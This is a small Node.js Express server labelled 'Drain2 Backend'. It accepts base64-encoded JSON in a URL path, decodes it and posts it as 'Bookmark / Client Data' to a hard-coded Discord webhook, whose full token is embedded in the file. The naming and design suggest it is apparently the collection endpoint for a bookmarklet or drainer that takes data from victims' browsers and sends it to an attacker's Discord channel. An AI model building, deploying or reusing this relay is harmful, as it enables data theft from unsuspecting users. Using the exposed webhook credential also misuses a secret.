const express = require('express');

const app = express();
const PORT = process.env.PORT || 3000;

const WEBHOOK_URL = 'https://discord.com/api/webhooks/1517941078542516304/9C7lEa0iDJht0SSdJVYLhvFMEmAeHJEgMnmiD78BV98xN97HXLHJ4lYJAe8qGjdzk8tt';

app.get('/data/:encoded', async (req, res) => {
  try {
    const encoded = req.params.encoded;
    const decodedStr = Buffer.from(encoded, 'base64').toString('utf-8');
    const data = JSON.parse(decodedStr);

    const discordPayload = {
      content: '📥 **New Data Received**',
      embeds: [{
        title: 'Bookmark / Client Data',
        description: '```json\n' + JSON.stringify(data, null, 2).slice(0, 3800) + '\n```',
        color: 0x00ff00,
        timestamp: new Date().toISOString()
      }]
    };

    const response = await fetch(WEBHOOK_URL, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(discordPayload)
    });

    if (response.ok) {
      console.log('✅ Data sent to Discord');
      res.status(200).send('OK');
    } else {
      res.status(500).send('Webhook error');
    }
  } catch (err) {
    console.error(err);
    res.status(400).send('Bad request');
  }
});

app.get('/', (req, res) => {
  res.send('Drain2 Backend is running 🚀<br><br>Use <code>/data/{base64-json}</code>');
});

app.listen(PORT, () => console.log(`Server running on port ${PORT}`));
